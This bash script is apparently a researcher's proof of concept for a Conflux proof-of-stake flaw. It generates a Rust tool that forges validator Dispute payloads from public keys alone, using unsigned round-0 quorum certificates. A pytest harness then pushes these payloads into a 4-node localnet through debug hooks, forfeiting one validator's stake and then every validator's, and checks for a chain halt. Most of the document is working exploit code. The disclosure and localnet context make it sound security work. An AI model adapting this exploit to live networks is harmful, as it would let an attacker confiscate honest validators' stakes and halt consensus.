#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE6.
#
# Root cause of RACE4/RACE5 failures:
#   The pacemaker advances rounds via TIMEOUTS while the block tree does not
#   advance (nothing commits). Requiring parent == block at round-1 therefore
#   skipped every round except h+1, so all shots landed on a stale round.
#   RACE3 (which passed) used the highest block as parent for SEVERAL rounds.
#   Round gaps are legal in DiemBFT: a proposal at round r may carry a QC for
#   a parent at round < r-1.
#
# RACE6:
#   * parent = highest block in the tree (HQC holder), used for all targets
#   * wide round window above it, PLUS the live pacemaker round read from
#     node0/pos.log (TRACE) so shots hit the round the network is actually in
#   * retries allowed (force_propose stamps a fresh timestamp per call)
#   * force-vote the chosen proposal each attempt (QC -> 3-chain commit)
#   * voting NEVER stopped
#   * clean attribution: all four accounts snapshotted; only victim may change
#
# Env: POC_PHASE2=0 -> skip halt phase
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE6 (round-window sweep + live pacemaker round)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE6)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC, which also carries the CIP-173 negative
  control. THIS run proves the same payload lands and commits in a real
  4-node network. Delivery uses test_posForcePropose: submission channel only.

ROUND TARGETING (the fix that matters)
  The pacemaker advances rounds via timeouts even when nothing commits, so the
  block tree's highest round lags the live round. Requiring parent at round-1
  (RACE5) skipped every target but h+1 and all shots hit a stale round.
  Here the highest block is the parent for a WINDOW of rounds, and the live
  round is additionally read from node0/pos.log (TRACE).
"""
import os, re, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE6 (round-window sweep + live pacemaker round)"
PHASE2 = os.environ.get("POC_PHASE2", "1") == "1"
WINDOW = 10          # rounds above the highest block to sweep each attempt


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    poslog = os.path.join(network.options.tmpdir, "node0", "pos.log")

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    def live_round():
        """Last pacemaker round from node0/pos.log (TRACE). None if unavailable."""
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 300_000))
                tail = f.read().decode("utf-8", "ignore")
            hits = re.findall(r'"round"\s*:\s*(\d+)', tail) + \
                   re.findall(r'\bround:\s*(\d+)', tail)
            return int(hits[-1]) if hits else None
        except Exception:
            return None

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n  {tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try: return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})"); return None

    def chosen(n):
        try: return n.test_posGetChosenProposal()
        except Exception: return None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee(); power_before = int(cb["totalVotingPower"], 0)
    print(f"\n  committee members={len(cb['nodes'])} total_power={power_before}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    shots = {}

    def sweep(target, max_attempts=70):
        ok = err = 0; samples = []
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            ch = chosen(node0)
            if isinstance(ch, dict) and "hash" in ch and "round" in ch:
                by_round.setdefault(int(ch["round"], 16), ch["hash"])
            if not by_round:
                print(f"  FATAL: no parent blocks; raw={blocks}")
                pytest.fail("cannot derive any parent block")

            h = max(by_round)
            parent = by_round[h]          # highest block = HQC holder
            lr = live_round()

            targets = set(range(h + 1, h + 1 + WINDOW))
            if lr is not None:
                targets.update({lr, lr + 1, max(1, lr - 1)})
            targets = sorted(r for r in targets if r > 0)

            if attempt == 0:
                print(f"  tree rounds={sorted(by_round)} live_round={lr}")
                print(f"  parent={parent[:16]}.. targets={targets}", flush=True)

            for r in targets:
                for n in nodes:
                    try:
                        n.test_posForcePropose(hex(r), parent, [target["payload"]])
                        ok += 1
                        shots[(n.index, r)] = shots.get((n.index, r), 0) + 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

            c = chosen(node0)
            if isinstance(c, dict) and "hash" in c:
                for n in nodes:
                    try: n.test_posForceVoteProposal(c["hash"])
                    except Exception: pass

            client.generate_empty_blocks(2)
            if avail(target["addr"]) == 0:
                return True, ok, err, samples, attempt + 1
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_h={h} live_round={live_round()} "
                      f"available={avail(target['addr'])}", flush=True)
            time.sleep(0.1)
        return False, ok, err, samples, max_attempts

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, att = sweep(v0)
    print(f"\n  force_propose OK={ok} ERR={err}  attempts={att}")
    for s in samples: print(f"  ERR: {s}")
    rounds_seen = sorted({r for (_n, r) in shots})
    print(f"  distinct (node,round) pairs={len(shots)}; rounds covered={rounds_seen}")
    print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
    print("        the debug hook. The victim signs nothing; evidence is fabricated.")
    assert landed, "dispute never committed — read OK/ERR and rounds covered above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\n  NOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("        maturity. The forfeit shows as availableVotes=0 plus")
    print("        exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    for v in victims[1:]:
        assert int(after1[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on node{v['i']} — attribution not clean"
    print("\n  attribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]: print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\n  victim present in committee: {present}")
    print("  (total_power is context only; committee size varies between terms")
    print("   for unrelated reasons, so it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\n  IMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT"); print("  Phase 1 complete. POC_PHASE2=1 adds halt.\n", flush=True); return

    banner("PHASE 2 — dispute remaining validators, then observe HALT")
    for v in victims[1:]:
        print(f"\n  target node{v['i']} {v['addr'][:18]}..", flush=True)
        l2, ok2, err2, s2, a2 = sweep(v)
        print(f"    OK={ok2} ERR={err2} attempts={a2} landed={l2}", flush=True)
        for s in s2: print(f"    ERR: {s}")
        assert l2, f"dispute against node{v['i']} never committed"
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — terminal state (inverted observation)")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={epA}; waiting for the boundary that elects the new committee...", flush=True)
    moved = False; deadline = time.time() + 180
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA: moved = True; break
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  epoch {epA} -> {epB} (boundary reached: {moved})", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    if ca2:
        for nd in ca2["nodes"]: print(f"    {json.dumps(nd)}")
    print("\n  halt watch: no committee -> no proposer, no quorum -> epoch must STOP.")
    print("  watching 45s...", flush=True)
    t_end = time.time() + 45
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    halted = (epC == epB)
    print(f"  epoch after watch = {epC}  -> halted={halted}", flush=True)
    assert (n2 == 0 or p2 == 0 or halted), \
        f"expected empty committee or halt (members={n2} power={p2} halted={halted})"

    banner("RESULT")
    print("  Phase 1: one validator forfeited; only it changed; excluded next term.")
    print("  Phase 2: all validators forfeited; terminal state observed above.")
    print("  Boundary: PoS unlock signal suppressed. PoW-contract fund effects")
    print("            are out of scope here.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running (PHASE2=${POC_PHASE2:-1})..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
